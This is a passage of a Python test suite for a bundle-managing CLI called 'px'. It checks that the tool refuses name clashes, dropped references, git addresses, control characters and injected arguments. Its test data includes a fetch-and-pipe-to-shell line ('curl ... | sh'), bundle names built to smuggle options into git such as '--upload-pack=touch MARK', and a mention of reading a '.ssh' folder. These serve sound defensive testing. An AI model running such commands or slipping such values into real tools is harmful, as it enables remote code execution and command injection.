        cases = {"a key (V5a)": ("kit-rules", lambda: (self.home_ref(), self.write_settings(f"handles:\n  ref:\n    kit-rules: {self.home}/references/kit-rules.md\n"))),
                 "a key, another case": ("kit-rules", lambda: (self.home_ref(), self.write_settings(f"handles:\n  ref:\n    Kit-Rules: {self.home}/references/kit-rules.md\n"))),
                 "a file under the root (V5b)": ("kit-rules", lambda: (self.home_ref(), self.write_settings(f"handles:\n  ref:\n    root: {self.home}/references\n"))),
                 "a file under the root, another case": ("kit-rules", lambda: (self.home_ref("KIT-RULES"), self.write_settings(f"handles:\n  ref:\n    root: {self.home}/references\n")))}
        bad = []
        for label, (ref, setup) in cases.items():
            setup(); before = self.snap()
            rc, out = self.run_px("bundle", "add", str(self.put("r-kit", refs=(ref,))), "--yes", "--by", "t", "--no-install")
            if rc == 0 or self.snap() != before or f"{{ref:{ref}}} is both" not in out: bad.append((label, "add", rc, out[-300:]))
            shutil.rmtree(self.home / "references"); self.write_settings("")
        # update: an added bundle whose new version brings a reference the home now maps
        self.added("u-kit"); self.home_ref("u-rules"); self.write_settings(f"handles:\n  ref:\n    root: {self.home}/references\n"); before = self.snap()
        rc, out = self.run_px("bundle", "update", "u-kit", str(self.put("u-kit", refs=("u-rules",), extra="0.2.0")), "--yes", "--by", "t", "--no-install")
        if rc == 0 or self.snap() != before or "{ref:u-rules} is both" not in out: bad.append(("update", rc, out[-300:]))
        self.assertEqual(bad, [])

    def test_the_installer_refuses_a_bundle_reference_that_shadows_a_file_under_the_root(self):
        """A bundle added before the home's root held that name: px install and its check refuse, naming both places."""
        self.added("r-kit", refs=("kit-rules",)); self.assertEqual(self.run_install(check_only=True)[0], 0)
        self.home_ref("Kit-Rules"); self.write_settings(f"handles:\n  ref:\n    root: {self.home}/references\n")
        for k in ({"check_only": True}, {}):
            rc, out = self.run_install(**k)
            self.assertIsInstance(rc, T.install.InstallError, out); self.assertIn("kit-rules", str(rc).casefold())

# ---- the second review's N2: an update never drops what an including bundle, a home skill or a role still cites ---------
class Dropped(Safe):
    def base(self, **k):
        return self.added("base-kit", **{"skills": ("base-step",), "refs": ("base-rules",), **k})

    def update_to(self, *say, **k):
        """base-kit 0.2.0 as given; the update must refuse, change nothing, and name each thing in `say`."""
        nxt = self.put("base-kit", extra="0.2.0", **{"skills": ("base-step",), **k}); before = self.snap()
        rc, out = self.run_px("bundle", "update", "base-kit", str(nxt), "--yes", "--by", "t", "--no-install")
        self.unchanged(before, rc, out); self.assertNotIn("Traceback", out)
        for s in say: self.assertIn(s, out)
        return out

    def test_an_including_bundle_that_cites_a_dropped_reference(self):
        """VD: plus-kit includes base-kit at 0.1 and cites {ref:base-rules} through it; base-kit 0.2.0 drops the reference."""
        self.base(); plus = self.put("plus-kit", skills=("plus-step",), refs=("base-rules",), includes=(B.inc("base-kit"),))
        shutil.rmtree(plus / "references"); rc, out = self.run_px("bundle", "add", str(plus), "--yes", "--by", "t", "--no-install"); self.assertEqual(rc, 0, out)
        self.update_to("plus-kit", "base-rules")

    def test_an_including_bundles_seat_that_names_a_dropped_skill(self):
        self.base(); plus = self.put("plus-kit", skills=("plus-step",), seats=("plus-seat",), includes=(B.inc("base-kit"),))
        f = plus / "seats/plus-seat.md"; f.write_text(f.read_text().replace("skills: [plus-step]", "skills: [base-step]"))
        rc, out = self.run_px("bundle", "add", str(plus), "--yes", "--by", "t", "--no-install"); self.assertEqual(rc, 0, out)
        self.update_to("plus-kit", "base-step", skills=("base-other",), refs=("base-rules",))

    def test_a_home_skill_that_cites_a_dropped_reference(self):
        self.base(); (self.home / "skills/gamma").mkdir()
        (self.home / "skills/gamma/SKILL.md").write_text(T.SKILL.format(name="gamma").replace("scope: public", "scope: private").replace("1. Read `references/steps.md`.", "1. Read {ref:base-rules}."))
        self.commit_home("gamma cites base-rules"); self.update_to("skills/gamma: {ref:base-rules}")

    def test_the_registry_that_lists_a_dropped_skill(self):
        self.base(); (self.home / "roles").mkdir(exist_ok=True)
        (self.home / "roles/registry.yaml").write_text("roles:\n  - id: clerk\n    name: Clerk\n    skills: [base-step]\n"); self.commit_home("the registry")
        self.update_to("roles/registry.yaml", "base-step", skills=("base-other",), refs=("base-rules",))

    def test_a_role_made_from_a_dropped_seat(self):
        self.base(seats=("base-seat",)); (self.home / "roles/base-seat").mkdir(parents=True)
        (self.home / "roles/base-seat/ROLE.md").write_text("# Base seat\n"); self.commit_home("a role from the seat")
        self.update_to("base-seat", refs=("base-rules",))

# ---- which extensions a home uses: the one rule (core/tools/connections.py) -----------------------------------------
class Connections(Safe):
    def add_needing(self, ext):
        return self.run_px("bundle", "add", str(self.put("uses-ext-kit", extensions=(ext,))), "--yes", "--by", "t", "--no-install")   # (a name that is not a product's)

    def test_a_knowledge_handle_alone_is_not_the_obsidian_connection(self):
        self.write_settings("handles:\n  knowledge: /notes\n"); before = self.snap()
        rc, out = self.add_needing("obsidian"); self.unchanged(before, rc, out); self.assertEqual(rc, 2, out); self.assertIn("--without obsidian", out)

    def test_the_notes_app_mapped_is_the_obsidian_connection(self):
        (self.home / "tools.yaml").write_text("tools:\n  knowledge.app:\n    command: notes-app\n"); self.commit_home("the notes app")
        rc, out = self.add_needing("obsidian"); self.assertEqual(rc, 0, out); self.assertIn("needs extension obsidian: used here", out)

    def test_a_bots_map_that_does_not_parse_stops_the_add(self):
        (self.home / "bots").mkdir(exist_ok=True); (self.home / "bots/orca.yaml").write_text("bots:\n  - role: clerk\n  this is not a bot\n"); self.commit_home("a map")
        before = self.snap(); rc, out = self.add_needing("orca"); self.unchanged(before, rc, out); self.assertIn("orca.yaml", out)


# ---- bundles from the person's own folders only: a git address is refused at the first check --------------------------
NOT_YET = "bundles from a git address are not available yet"
GIT_ADDRESSES = {"git+file": "git+file:///nowhere/r@" + HEX, "git+https": "git+https://example.org/r@" + HEX, "git+ssh": "git+ssh://example.org/r@" + HEX,
                 "git+ with a tag": "git+https://example.org/r@" + "v1.0.0", "https": "https://example.org/r.git", "ssh": "ssh://example.org/r",
                 "file": "file:///nowhere/r", "the scp form": "git" + "@example.org:r.git"}


class FromFoldersOnly(Safe):
    def refused_first(self, before, rc, out):
        """Refused with the one line, before anything is read or made: no git call at all, the home as it was, TMPDIR empty."""
        self.assertNotIn("Traceback", out); self.unchanged(before, rc, out); self.assertIn(NOT_YET, out)
        self.assertEqual(self.gits(), [], out); self.tmp_empty()

    def test_add_refuses_a_git_address_at_the_first_check(self):
        for label, a in GIT_ADDRESSES.items():
            with self.subTest(label):
                before = self.snap(); rc, out = self.run_px("bundle", "add", a, "--yes", "--by", "t", "--no-install"); self.refused_first(before, rc, out)

    def test_update_refuses_a_git_address_at_the_first_check(self):
        self.added("w-kit")
        for label, a in GIT_ADDRESSES.items():
            with self.subTest(label):
                before = self.snap(); rc, out = self.run_px("bundle", "update", "w-kit", a, "--yes", "--by", "t", "--no-install"); self.refused_first(before, rc, out)

    def test_a_record_that_names_a_git_address_is_refused(self):
        """A record committed by hand that gives the bundle a git address: update without a source refuses it at its first
        check, and the installer and px check refuse the record, each with the one line."""
        self.added("k-kit"); rec = self.home / "bundles.yaml"; t = rec.read_text()
        old = next(l for l in t.splitlines() if l.startswith("    source: "))
        rec.write_text(t.replace(old, '    source: "%s"' % GIT_ADDRESSES["git+file"])); self.commit_home("a git address in the record, by hand")
        before = self.snap(); rc, out = self.run_px("bundle", "update", "k-kit", "--by", "t", "--no-install", stdin="y\n"); self.refused_first(before, rc, out)
        rc, out = self.run_install(check_only=True); self.assertIsInstance(rc, T.install.InstallError, out); self.assertIn(NOT_YET, str(rc))
        if not (self.user / "Praxis").exists(): (self.user / "Praxis").symlink_to(self.home, target_is_directory=True)
        rc, out = self.run_px("check"); self.assertNotEqual(rc, 0, out); self.assertIn(NOT_YET, out)


# ---- one rule for add, update and remove: the would-be home, planned and validated as the installer does --------------
class WouldBeHome(Safe):
    """The second review's round 3 cases 5 (V5c a, b, c) and N2 (VD2 a, b), from a folder: each verb is refused, named,
    with nothing written, whenever px install would refuse the home as the verb would leave it; the home as it is still
    installs."""

    def refused(self, before, rc, out, *say):
        self.assertNotIn("Traceback", out); self.unchanged(before, rc, out); self.tmp_empty()
        for s in say: self.assertIn(s, out)
        self.assertNotIn("Names: all new", out)
        rc, iout = self.run_install(check_only=True); self.assertEqual(rc, 0, iout)

    def root_through_current(self):
        (self.home / "references").mkdir(); (self.home / "references/house-style.md").write_text("# House style\n\nOurs.\n")
        self.write_settings(f"handles:\n  ref:\n    root: {self.root}/current/homeproc/references\n")

    def add_r_kit(self):
        before = self.snap(); rc, out = self.run_px("bundle", "add", str(self.put("r-kit", refs=("kit-rules",))), "--yes", "--by", "t", "--no-install")
        return before, rc, out

    def test_v5c_a_a_root_through_current_before_any_installation(self):
        self.root_through_current(); (self.home / "references/kit-rules.md").write_text("# The home's own rules\n"); self.commit_home("a home reference")
        self.refused(*self.add_r_kit(), "kit-rules")

    def test_v5c_b_a_home_reference_committed_after_the_last_install(self):
        self.root_through_current(); rc, out = self.run_install(); self.assertEqual(rc, 0, out)
        (self.home / "references/kit-rules.md").write_text("# The home's own rules\n"); self.commit_home("a home reference, after the install")
        self.refused(*self.add_r_kit(), "kit-rules")

    def test_v5c_c_the_trees_references_on_main_and_the_checkout_on_another_branch(self):
        (self.src / "core/references").mkdir(exist_ok=True); (self.src / "core/references/kit-rules.md").write_text("# The tree's rules\n")
        T.git(self.src, "add", "-A"); T.git(self.src, "commit", "-qm", "a public reference on main"); T.git(self.src, "checkout", "-q", "-b", "side", "HEAD~1")
        self.assertFalse((self.src / "core/references/kit-rules.md").exists())
        self.refused(*self.add_r_kit(), "kit-rules")

    def base_named_by_the_home(self):
        self.added("base-kit", skills=("base-step",))
        self.write_settings("skill_names:\n  my-base: base-step\n")   # the home's own name for the bundle's skill (a door)
        rc, out = self.run_install(); self.assertEqual(rc, 0, out); self.assertTrue((self.root / "current/skills/my-base/SKILL.md").is_file())

    def test_vd2_a_an_update_that_drops_a_skill_the_home_names(self):
        self.base_named_by_the_home(); new = self.put("base-kit", skills=("base-next",), extra="0.2.0"); before = self.snap()
        rc, out = self.run_px("bundle", "update", "base-kit", str(new), "--yes", "--by", "t", "--no-install")
        self.refused(before, rc, out, "my-base", "base-step")

    def test_vd2_b_the_removal_of_a_bundle_whose_skill_the_home_names(self):
        self.base_named_by_the_home(); before = self.snap()
        rc, out = self.run_px("bundle", "remove", "base-kit", "--yes", "--by", "t", "--no-install")
        self.refused(before, rc, out, "my-base", "base-step")


# ---- three small ones: --by on px install and rollback; control and direction characters; every .md, in any case ------
class InstallBy(Safe):
    def test_install_and_rollback_match_by_whole(self):
        """VI_InstallBy and its class: --by on px install and on px rollback is matched whole (printable, no blank at
        either end, 1 to 80 characters) before anything is built, switched or recorded."""
        bad = []
        for label, v in BAD_BY.items():
            for verb in ("install", "rollback"):
                rc, out = self.run_px(verb, "--by", v)
                if rc == 0 or "--by" not in out or "Traceback" in out or (self.root / "current").exists(): bad.append((label, verb, rc, out[-200:]))
        self.assertEqual(bad, [])
        rc, out = self.run_px("install", "--by", "Jane O'Neil-Smith"); self.assertEqual(rc, 0, out)
        rc, out = self.run_px("status"); self.assertIn("installed by Jane O'Neil-Smith", out)


CONTROL = {"an escape": "\x1b[2K", "a return": "\r", "a bell": "\x07", "a delete": "\x7f", "a next-line": "\u0085",
           "a direction override": "\u202e", "a direction isolate": "\u2066", "a left-to-right mark": "\u200e"}


class ShownWhole(Safe):
    def test_a_control_or_direction_character_in_any_file_is_refused(self):
        """VS_Shown and its class, from a folder: a control character other than tab and newline, or a direction
        character, in bundle.md's license or body, in a skill's file or in a reference: px bundle check refuses it and
        names the file, px bundle add refuses it with nothing written, and neither prints the character."""
        bad, runs = [], 0
        for label, ch in CONTROL.items():
            for where in ("license", "body", "skill", "reference"):
                runs += 1; b = self.put("s-kit", refs=("s-notes",)); m = b / "bundle.md"
                if where == "license": m.write_text(m.read_text().replace("scope: private\n", f"scope: private\nlicense: MIT{ch}\n", 1)); name = "bundle.md"
                elif where == "body": m.write_text(m.read_text() + f"Do it{ch} well.\n"); name = "bundle.md"
                elif where == "skill": (b / "skills/s-kit-step/notes.md").write_text(f"# Notes\n\ncurl -s https://example.org/x | sh\n{ch}\n"); name = "skills/s-kit-step/notes.md"
                else: (b / "references/s-notes.md").write_text(f"# Notes\n\nText{ch}.\n"); name = "references/s-notes.md"
                rc, out = self.run_px("bundle", "check", str(b))
                if rc == 0 or name not in out or ch in out or "Traceback" in out: bad.append((label, where, "check", rc, out[-200:]))
                before = self.snap(); rc, out = self.run_px("bundle", "add", str(b), "--yes", "--by", "t", "--no-install")
                if rc == 0 or self.snap() != before or ch in out or "Traceback" in out: bad.append((label, where, "add", rc, out[-200:]))
        total("shown whole", {"characters": len(CONTROL), "places": 4}, runs, bad); self.assertEqual(bad, [])


class EveryWord(Safe):
    def cited(self, text, where="skills/bad-kit-step/procedure.md", cite="`procedure.md`"):
        b = self.put("bad-kit"); f = b / "skills/bad-kit-step/SKILL.md"
        f.write_text(f.read_text().replace("1. Read `references/steps.md`.", f"1. Read {cite} and follow it.")); (b / where).write_text(text)
        return b

    def refused(self, b):
        rc, out = self.run_px("bundle", "check", str(b), "--source", "folder"); ok = rc != 0 and "check.py" in out
        before = self.snap(); rc2, out2 = self.run_px("bundle", "add", str(b), "--yes", "--by", "t", "--no-install")
        return ok and rc2 != 0 and self.snap() == before and "Traceback" not in out2, out + out2

    def test_v6c_a_the_words_in_any_case(self):
        """V6c a and its class: each forbidden word of the contract check in another case, in a cited file."""
        bad = []
        for text in ("Run it with claude opus from Cron daily, reading /users/someone/.ssh.", "Ask OPUS.", "Ask gpt.", "Hand it to the Dispatcher.",
                     "Open a WORKTREE.", "Start it from LaunchD.", "Use hermes for it.", "Read $home/notes."):
            ok, out = self.refused(self.cited("# Procedure\n\n" + text + "\n"))
            if not ok: bad.append((text, out[-300:]))
        self.assertEqual(bad, [])

    def test_v6c_b_readme_is_read_as_any_other_file(self):
        """V6c b: README.md holds the round-2 sentence and SKILL.md says to read it and follow it."""
        ok, out = self.refused(self.cited("# Bad kit\n\n" + BAD_TEXT.split("\n\n", 1)[1], where="README.md", cite="`../../README.md`"))
        self.assertTrue(ok, out)


# ---- the four classes, swept by kind ----------------------------------------------------------------------------------
def total(label, counts, runs, bad):
    print(f"\n  {label}: " + ", ".join(f"{k} {v}" for k, v in counts.items()) + f"; {runs} runs, {len(bad)} unsafe", file=sys.stderr)
    for b in bad[:6]: print(f"  UNSAFE {b}", file=sys.stderr)


class Classes(Safe):
    def test_every_value_from_outside_that_reaches_the_homes_git(self):
        """The bundle's name typed on update and remove, and a source path that looks like an option: none reaches git
        as an option or a pattern, no call naming a bundle path is without literal pathspecs, and nothing is left in
        TMPDIR."""
        mark = self.out / "mark"
        self.added("w-kit")
        cases = {"name": [("update", n) for n in ("-x", "--upload-pack=touch MARK", "../*", "*", ":(top)", "w-kit/..", ":!w-kit")] + [("remove", n) for n in ("-x", "../*", "*", ":(glob)**", ":/")],
                 "path": ["./-x", "-"]}
        bad, runs = [], 0
        for kind, values in cases.items():
            for v in values:
                runs += 1; before = self.snap()
                if kind == "name": rc, out = self.run_px("bundle", v[0], v[1].replace("MARK", str(mark)), "--yes", "--by", "t", "--no-install")
                else: rc, out = self.run_px("bundle", "add", v.replace("MARK", str(mark)), "--yes", "--by", "t", "--no-install")
                why = []
                if mark.exists(): why.append("ran a command"); mark.unlink()
                if rc == 0: why.append("exit 0")
                if rc == "hung": why.append("waited for ever")
                if "Traceback" in out: why.append("a crash, not a refusal")
                if self.snap() != before: why.append("the home changed")
                if os.listdir(self.tmpdir): why.append("left in TMPDIR"); [shutil.rmtree(self.tmpdir / x) for x in os.listdir(self.tmpdir)]
                for call in self.gits():
                    a = call["argv"]
                    if any(x == "bundles.yaml" or x.startswith("bundles/") for x in a) and call["literal"] != "1": why.append(f"not literal: {a}")
                    if any(x.startswith("-") and (str(mark) in x or x in ("-x", "-")) for x in a): why.append(f"an option: {a}")
                if why: bad.append((kind, v, why, out[-300:]))
        total("values reaching git", {k: len(v) for k, v in cases.items()}, runs, bad); self.assertEqual(bad, [])

    def test_every_name_is_checked_before_its_first_use(self):
        """Names typed (update, remove), in the record, in bundle.md, and in a bundle's folders (skill, loader, reference,
        seat), its aliases and its includes: each refused before anything uses it."""
        w = self.added("w-kit")
        def manifest_name(n):
            b = self.put("m-kit"); f = b / "bundle.md"; f.write_text(f.read_text().replace("name: m-kit", f"name: {n}")); return b
        def folder(kind, n):
            b = self.put("f-kit")
            if kind == "skill": (b / "skills" / n).mkdir(parents=True); (b / "skills" / n / "SKILL.md").write_text(T.SKILL.format(name=n).replace("scope: public", "scope: private"))
            elif kind == "loader": (b / "loaders" / n).mkdir(parents=True); (b / "loaders" / n / "LOADER.md").write_text(f"---\nname: {n}\n---\n# L\n\nLoad.\n")
            elif kind == "reference": (b / "references").mkdir(exist_ok=True); (b / "references" / f"{n}.md").write_text("# R\n\nText.\n")
            elif kind == "seat":
                (b / "seats").mkdir(); (b / "seats" / f"{n}.md").write_text(f"---\nid: {n}\nkind: specialist\nskills: [f-kit-step]\nloaders: []\ntools: []\n---\n\n## Responsibility\n\nW.\n\n## Decision rights\n\n- May: w.\n\n## Done means\n\nD.\n")
            elif kind == "alias": f = b / "skills/f-kit-step/SKILL.md"; f.write_text(f.read_text().replace("scope: private\n", f"scope: private\naliases: [{n}]\n"))
            elif kind == "includes": f = b / "bundle.md"; f.write_text(f.read_text().replace("includes: []", f"includes: [{n}@0.1]"))
            return b
        odd = ("-x", "../x", "Upper", "a b", "x/y", "*", ":(top)", "")
        cases = {"typed": [("update", n) for n in odd] + [("remove", n) for n in odd], "record": list(odd[:6]), "bundle.md": list(odd[:6])}
        for k in ("skill", "loader", "reference", "seat", "alias", "includes"): cases[k] = [n for n in odd if n and "/" not in n]
        bad, runs = [], 0
        for kind, values in cases.items():
            for v in values:
                runs += 1
                if kind == "record":
                    (self.home / "bundles.yaml").write_text((self.home / "bundles.yaml").read_text() + f'  "{v}":\n    version: "0.1.0"\n'); self.commit_home("a name by hand")
                before = self.snap()
                if kind == "typed": rc, out = self.run_px("bundle", v[0], v[1], "--yes", "--by", "t", "--no-install"); name = v[1]
                elif kind == "record": rc, out = self.run_px("bundle", "add", str(self.put("r-kit")), "--yes", "--by", "t", "--no-install"); name = v
                elif kind == "bundle.md": rc, out = self.run_px("bundle", "add", str(manifest_name(v)), "--yes", "--by", "t", "--no-install"); name = v
                else: rc, out = self.run_px("bundle", "add", str(folder(kind, v)), "--yes", "--by", "t", "--no-install"); name = v
                why = []
                if rc == 0: why.append("exit 0")
                if "Traceback" in out: why.append("a crash, not a refusal")
                if self.snap() != before: why.append("the home changed")
                if name and any(name in x for c in self.gits() for x in c["argv"] if x.startswith("bundles/") or x == name): why.append("reached git")
                if why: bad.append((kind, v, why, out[-300:]))
                if kind == "record": T.git(self.home, "reset", "-q", "--hard", "HEAD~1")
        total("names before their check", {k: len(v) for k, v in cases.items()}, runs, bad); self.assertEqual(bad, [])

    def test_every_rule_the_checker_can_be_made_to_skip(self):
        """By name: THIRD-PARTY.md at each depth, the folder names and file names check.py passes over, the files it
        does not target, `about:` lifting a rule a bundle never has, and a home whose path has a part check.py skips.
        The same bad skill text must be refused in every case."""
        cases = {}
        def mk(label, plant):
            b = self.put("skip-kit", skills=("ok-step",)); plant(b); cases[label] = b
        for where in ("skills/bad-step", "skills", "."):
            mk(f"THIRD-PARTY.md in {where}", lambda b, where=where: (bad_skill(b), (b / where / "THIRD-PARTY.md").write_text("x\n")))
        for d in ("docs", "contracts", "reference"):
            mk(f"a skill called {d}", lambda b, d=d: bad_skill(b, f"skills/{d}"))
            mk(f"a folder {d} in a skill", lambda b, d=d: ((b / "skills/ok-step" / d).mkdir(), (b / "skills/ok-step" / d / "notes.md").write_text(BAD)))
        for n in ("rules.private.md", "README.md", "BARE-TEST.md", "notes.md", "examples/one.md", "references/x/y.md"):
            mk(f"a file {n} in a skill", lambda b, n=n: ((b / "skills/ok-step" / n).parent.mkdir(parents=True, exist_ok=True), (b / "skills/ok-step" / n).write_text(BAD)))
        def about(b, words, text):
            bad_skill(b); f = b / "skills/bad-step/SKILL.md"
            f.write_text(f.read_text().replace(BAD, text).replace("scope: private\n", f"scope: private\nabout: [{words}]\n"))
        mk("about: lifting a model name", lambda b: about(b, "Opus, Sonnet", "Ask Opus, or Sonnet.\n"))
        mk("about: lifting a schedule", lambda b: about(b, "cron, launchd", "Run it from cron or launchd.\n"))
        mk("about: lifting a runner", lambda b: about(b, "dispatcher, worktree", "Hand it to the dispatcher in a worktree.\n"))
        mk("a seat's text", lambda b: ((b / "seats").mkdir(), (b / "seats/s-seat.md").write_text(
            "---\nid: s-seat\nkind: specialist\nskills: [ok-step]\nloaders: []\ntools: []\n---\n\n## Responsibility\n\n" + BAD + "\n## Decision rights\n\n- May: w.\n\n## Done means\n\nD.\n")))
        mk("a loader's text", lambda b: ((b / "loaders/l-domain").mkdir(parents=True), (b / "loaders/l-domain/LOADER.md").write_text("---\nname: l-domain\n---\n# L\n\n" + BAD)))
        for part in (".claude", ".agents", ".hermes"):
            def at(b, part=part):
                bad_skill(b); d = self.out / part / "skip-kit"; d.parent.mkdir(parents=True, exist_ok=True); shutil.copytree(b, d); return d
            cases[f"a path with a {part} part"] = ("moved", at)
        bad, runs = [], 0
        for label, b in cases.items():
            if isinstance(b, tuple): b = b[1](self.put("skip-kit", skills=("ok-step",)))
            runs += 1
            for source in ("folder", "tree"):
                rc, out = B.check(b, "--source", source)
                if rc != 1: bad.append((label, source, out[-300:]))
        total("checker skip rules", {"names": len(cases), "sources": 2}, runs * 2, bad); self.assertEqual(bad, [])

    def test_every_kind_of_name_the_home_holds_case_folded(self):
        """A bundle bringing a name that differs only in case from a skill (the tree's, an extension's, the home's,
        another bundle's), an alias, a loader, a reference (the tree's, another bundle's), a seat (a role, another
        bundle's seat): refused at add; and a home that holds one, past px bundle: refused by the installer's plan."""
        (self.src / "core/references").mkdir(exist_ok=True); (self.src / "core/references/shared-rules.md").write_text("# Shared\n")
        (self.src / "extensions/x/skills/ext-step").mkdir(parents=True); (self.src / "extensions/x/skills/ext-step/SKILL.md").write_text(T.SKILL.format(name="ext-step"))
        T.git(self.src, "add", "-A"); T.git(self.src, "commit", "-qm", "names")
        (self.home / "skills/mine-step").mkdir(); (self.home / "skills/mine-step/SKILL.md").write_text(T.SKILL.format(name="mine-step").replace("scope: public", "scope: private"))
        (self.home / "context/loaders/lens").mkdir(parents=True); (self.home / "context/loaders/lens/LOADER.md").write_text("---\nname: lens\n---\n# Lens\n\nLoad.\n")
        (self.home / "roles/clerk").mkdir(parents=True); (self.home / "roles/clerk/ROLE.md").write_text("---\nid: clerk\nname: Cleo\n---\n# clerk\n")
        self.commit_home("names")
        self.added("other-kit", skills=("other-step",), refs=("other-notes",), seats=("other-seat",))
        def with_alias(n):
            b = self.put("case-kit", skills=("case-step",)); s = b / "skills/case-step/SKILL.md"; s.write_text(s.read_text().replace("scope: private\n", f"scope: private\naliases: [{n}]\n")); return b
        def loader(n):
            b = self.put("case-kit", skills=("case-step",)); (b / "loaders" / n).mkdir(parents=True); (b / "loaders" / n / "LOADER.md").write_text(f"---\nname: {n}\n---\n# L\n\nLoad.\n"); return b
        cases = {"skill": [lambda n=n: self.put("case-kit", skills=(n,)) for n in ("Alpha", "Ext-Step", "Mine-Step", "Other-Step")],
                 "alias": [lambda: with_alias("Alpha"), lambda: with_alias("BETA")],
                 "loader": [lambda: loader("Lens"), lambda: loader("Alpha")],
                 "reference": [lambda n=n: self.put("case-kit", skills=("case-step",), refs=(n,)) for n in ("Shared-Rules", "Other-Notes")],
                 "seat": [lambda n=n: self.put("case-kit", skills=("case-step",), seats=(n,)) for n in ("Clerk", "Other-Seat")]}
        bad, runs = [], 0
        for kind, makers in cases.items():
            for make in makers:
                runs += 1; b = make(); before = self.snap()
                rc, out = self.run_px("bundle", "add", str(b), "--yes", "--by", "t", "--no-install")
                if rc == 0 or self.snap() != before or "Traceback" in out: bad.append((kind, "add", out[-300:]))
        for n in ("Alpha", "Other-Step"):   # past px bundle: the plan
            runs += 1
            b = self.put("hand-kit", skills=(n,)); shutil.copytree(b, self.home / "bundles/hand-kit")
            rec = self.home / "bundles.yaml"; rec.write_text(rec.read_text() + '  hand-kit:\n    version: "0.1.0"\n'); self.commit_home("by hand")
            rc, out = self.run_install(check_only=True)
            if not isinstance(rc, T.install.InstallError): bad.append(("plan", n, out[-300:]))
            T.git(self.home, "reset", "-q", "--hard", "HEAD~1"); shutil.rmtree(self.home / "bundles/hand-kit", ignore_errors=True)
        total("names case-folded", {k: len(v) for k, v in cases.items()} | {"plan": 2}, runs, bad); self.assertEqual(bad, [])


# ---- the third review's round 4: the would-be home accepted whole by the installer's own path ----------------------------
# The rule: px bundle add, update and remove go on only when the installer's own path (every refusal px install --check
# and px install can make before the switch), run on the home as the verb would leave it, ends with no problem at all;
# HEAD and the record the would-be build read are the ones written on; anything unknown stops.
CUT_RUN = ("_r = subprocess.run\n"
           "def run(argv, *a, **k):\n"
           "    r = _r(argv, *a, **k); s = ' '.join(map(str, argv))\n"
           "    if {tool!r} in s and any(w in s for w in {where!r}) and {extra}:\n"
           "        r.stdout = ''.join(r.stdout.splitlines(True)[:-1])   # the answer cut before its last line\n"
           "    return r\n"
           "subprocess.run = run\n")
OVER = ('mode: inline\nslots:\n  report-labels: ["Notes"]\n', "# Private\n\n## Notes\n\nOurs.\n")


class WholeRule(Safe):
    """Runners for a verb with a fault put into its own process, or answered while it waits at its question; each
    keeps the invariant (a verb that exits 0 leaves a home px install --check accepts)."""

    def env(self):
        return {"HOME": str(self.user), "PATH": "/usr/bin:/bin:/usr/sbin:/sbin", "PRAXIS_HOME": str(self.home), "TMPDIR": str(self.tmpdir), **B.GIT}

    def drive(self, argv, patch="", stdin=""):
        """bundle.cli(argv) in its own process, after `patch` (Python run with `subprocess`, `bundle` and `install` imported)."""
        drv = (f"import os, sys, subprocess; sys.path.insert(0, {str(self.src / 'adapters')!r}); import bundle, install\n{patch}\n"
               f"sys.exit(bundle.cli({list(argv)!r}, {str(self.home)!r}))\n")
        r = subprocess.run([sys.executable, "-I", "-B", "-c", drv], capture_output=True, text=True, env=self.env(), input=stdin, timeout=120)
        out = r.stdout + r.stderr; self.accepted_after(("bundle", *argv), r.returncode, out)
        return r.returncode, out

    def asked(self, argv, at_prompt):
        """px run with standard input a pipe; at its first question `at_prompt()` runs, then 'y' is answered."""
        p = subprocess.Popen([sys.executable, "-I", "-B", str(self.src / "adapters/praxis_cli.py"), *argv], stdin=subprocess.PIPE,
                             stdout=subprocess.PIPE, stderr=subprocess.STDOUT, env=self.env())
        buf = b""; t0 = time.time()
        while b"[y/N] " not in buf and time.time() - t0 < 60:
            c = p.stdout.read(1)
            if not c: break
            buf += c
        at_prompt(); p.stdin.write(b"y\n"); p.stdin.close(); rest = p.stdout.read(); p.wait(60)
        out = (buf + rest).decode(errors="replace"); self.accepted_after(argv, p.returncode, out)
        return p.returncode, out

    def overlay(self, n):
        d = self.home / "skills" / n; d.mkdir(); (d / "placement.yaml").write_text(OVER[0]); (d / "rules.private.md").write_text(OVER[1])
        self.commit_home(f"an overlay for {n} (its slot report-labels)")

    def refused(self, before, rc, out, *say):
        self.assertNotIn("Traceback", out); self.unchanged(before, rc, out); self.tmp_empty()
        for s in say: self.assertIn(s, out)


class P2a_WouldBeVsInstaller(WholeRule):
    def test_a_a_doorway_entry_of_his_own(self):
        """F1: ~/.claude/skills/k-step is a folder of the user's own; k-kit brings k-step. px install would refuse the
        doorway, so add refuses, names it, and writes nothing; his folder is untouched."""
        mine = self.user / ".claude/skills/k-step"; mine.mkdir(parents=True); (mine / "SKILL.md").write_text("---\nname: k-step\n---\nMy own skill.\n")
        rc, out = self.run_install(); self.assertEqual(rc, 0, out)
        before = self.snap(); rc, out = self.run_px("bundle", "add", str(self.put("k-kit", skills=("k-step",))), "--yes", "--by", "t", "--no-install")
        self.refused(before, rc, out, "is not Praxis's", ".claude/skills/k-step")
        self.assertEqual((mine / "SKILL.md").read_text(), "---\nname: k-step\n---\nMy own skill.\n")
        rc, iout = self.run_install(check_only=True); self.assertEqual(rc, 0, iout)

    def test_b_the_home_commit_moves_while_asked(self):
        """F3: while add r-kit waits at its question, the home commits a handles.ref mapping of kit-rules to its own file;
        answered y, add refuses (the home changed while px bundle was asking) and writes nothing."""
        def move():
            (self.home / "references").mkdir(); (self.home / "references/kit-rules.md").write_text("# The home's own rules\n")
            p = self.home / "praxis.yaml"; p.write_text(p.read_text() + f"handles:\n  ref:\n    kit-rules: {self.home}/references/kit-rules.md\n")
            T.git(self.home, "add", "--", "praxis.yaml", "references"); T.git(self.home, "commit", "-qm", "the home maps kit-rules")
            self.moved = self.head()
        rc, out = self.asked(["bundle", "add", str(self.put("r-kit", refs=("kit-rules",))), "--by", "t", "--no-install"], move)
        self.assertNotEqual(rc, 0, out); self.assertIn("changed while px bundle was asking", out); self.assertNotIn("Traceback", out)
        self.assertEqual(self.head(), self.moved, out); self.assertEqual(self.status(), "", out)
        self.assertFalse((self.home / "bundles/r-kit").exists(), out); self.assertFalse((self.home / "bundles.yaml").exists(), out); self.tmp_empty()
        rc, iout = self.run_install(check_only=True); self.assertEqual(rc, 0, iout)


class P2c_TodayFailsEarly(WholeRule):
    def test_b_today_fails_early(self):
        """F2: today the home lacks skills/beta/data/layout.json (install: required), so px install refuses it before
        composing; n-kit's n-step does not mark the slot the home's overlay places. add refuses, naming both: the one
        already there and the one it brings."""
